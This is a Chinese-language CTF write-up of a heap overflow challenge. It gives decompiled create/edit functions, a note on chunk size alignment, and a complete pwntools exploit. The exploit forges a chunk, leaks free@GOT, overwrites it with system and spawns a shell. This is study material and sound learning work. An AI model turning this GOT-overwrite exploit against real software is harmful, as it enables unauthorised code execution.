- [[#整体思路|整体思路]]
- [[#源文件：|源文件：]]
- [[#第一步，伪造fake_chunk|第一步，伪造fake_chunk]]
- [[#申请伪造chunk，进行堆溢出，修改信息堆，打印出free_got地址|申请伪造chunk，进行堆溢出，修改信息堆，打印出free_got地址]]
- [[#修改free_got为system地址，进行getshell|修改free_got为system地址，进行getshell]]
- [[#1|1]]
- [[#exp：|exp：]]



# 整体思路

利用 堆溢出（原理查看[[#1]]），伪造fake_chunk，然后申请fake_chunk，向前溢出覆盖chunk2，由于我们之前申请的chunk1是0x10，所以这里申请时原本存储数据的地方变成信息存储，然后0x80的位置变成数据存储，这样我们就有一块8字节的got堆，然后show2可以打印出got地址（这里溢出到的位置是原本存储所谓用户申请堆地址的位置），后续edit堆2的时候由于堆的数据地址被改成free的got地址了，所以edit可以更改free的地址，这样的话我们释放chunk3，就能成功getshell

# 源文件：

```c++
unsigned __int64 create_heap()
{
  __int64 v0; // rbx
  int i; // [rsp+4h] [rbp-2Ch]
  size_t size; // [rsp+8h] [rbp-28h]
  char buf[8]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 v5; // [rsp+18h] [rbp-18h]

  v5 = __readfsqword(0x28u);
  for ( i = 0; i <= 9; ++i )
  {
    if ( !*(&heaparray + i) )
    {
      *(&heaparray + i) = malloc(0x10uLL);      // 
                                                // 这里是一个字的存储，存在一个16字节堆
      if ( !*(&heaparray + i) )
      {
        puts("Allocate Error");
        exit(1);
      }
      printf("Size of Heap : ");
      read(0, buf, 8uLL);
      size = atoi(buf);
      v0 = (__int64)*(&heaparray + i);
      *(_QWORD *)(v0 + 8) = malloc(size);       // 在第二个字的堆位置申请指定大小的堆
      if ( !*((_QWORD *)*(&heaparray + i) + 1) )
      {
        puts("Allocate Error");
        exit(2);
      }
      *(_QWORD *)*(&heaparray + i) = size;      // 第一个字存储大小
      printf("Content of heap:");
      read_input(*((_QWORD *)*(&heaparray + i) + 1), size);// 
                                                // 在第二个字存储数据（也就是第二个堆）
      puts("SuccessFul");
      return __readfsqword(0x28u) ^ v5;
    }
  }
  return __readfsqword(0x28u) ^ v5;
}
```

```python
unsigned __int64 edit_heap()
{
  int v1; // [rsp+Ch] [rbp-14h]
  char buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v3; // [rsp+18h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  printf("Index :");
  read(0, buf, 4uLL);
  v1 = atoi(buf);
  if ( (unsigned int)v1 >= 0xA )
  {
    puts("Out of bound!");
    _exit(0);
  }
  if ( *(&heaparray + v1) )
  {
    printf("Content of heap : ");
    read_input(*((void **)*(&heaparray + v1) + 1), *(_QWORD *)*(&heaparray + v1) + 1LL);
    puts("Done !");
  }
  else
  {
    puts("No such heap !");
  }
  return __readfsqword(0x28u) ^ v3;
}
```

![Pasted image 20260822120616.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260822120616.png>)

![Pasted image 20260822120625.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260822120625.png>)

# 第一步，伪造fake_chunk

![Pasted image 20260822120127.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260822120127.png>)

![Pasted image 20260822120210.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260822120210.png>)
# 申请伪造chunk，进行堆溢出，修改信息堆，打印出free_got地址

![Pasted image 20260822120446.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260822120446.png>)

`0x7f04b3ae6540`

# 修改free_got为system地址，进行getshell

```python
payload3=p64(system)
edit(2,payload3)
delete(3)
```

# 1

```text
// 基本规则：分配大小对齐到 16 字节的倍数
// 公式: 实际分配 = (请求大小 + 0x10 + 0xF) & ~0xF
请求 0x01 → 实际分配 0x20 (32字节)
请求 0x10 → 实际分配 0x20 (32字节)
请求 0x18 → 实际分配 0x20 (32字节) 
请求 0x20 → 实际分配 0x30 (48字节)
请求 0x28 → 实际分配 0x30 (48字节)
请求 0x30 → 实际分配 0x40 (64字节)
```

# exp：

```python
from pwn import *
from LibcSearcher import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

p = process('./d')
e = ELF('./d')

def create(size, content):
    p.recvuntil(b'Your choice :')
    p.sendline(b'1')
    p.recvuntil(b'Size of Heap : ')
    p.sendline(str(size).encode())
    p.recvuntil(b'Content of heap:')
    p.sendline(content)

def edit(index,content):
    p.recvuntil(b'Your choice :')
    p.sendline(b'2')
    p.recvuntil(b'Index :')
    p.sendline(str(index).encode())
    p.recvuntil(b'Content of heap : ')
    p.sendline(content)

def show(index):
    p.recvuntil(b'Your choice :')
    p.sendline(b'3')
    p.recvuntil(b'Index :')
    p.sendline(str(index).encode())

def delete(index):
    p.recvuntil(b'Your choice :')
    p.sendline(b'4')
    p.recvuntil(b'Index :')
    p.sendline(str(index).encode())

create(0x18,b'hhhh')#chunk0
create(0x10,b'aaaa')#chunk1
create(0x10,b'pppp')#chunk2
create(0x10,b'/bin/sh\x00')#chunk3

payload1=b'a'*0x18+p8(0x81)
edit(0,payload1)
delete(1)

size=0x8
payload2=b'a'*0x40+p64(size)+p64(e.got["free"])
create(0x70,payload2)

show(2)
p.recvuntil("Content : ")
free_addr=u64(p.recvuntil("Done")[:-5].ljust(8,b'\x00'))
print(hex(free_addr))
libc=LibcSearcher("free",free_addr)
libc_base=free_addr-libc.dump("free")
system=libc_base+libc.dump("system")

payload3=p64(system)
edit(2,payload3)
delete(3)

p.interactive()

```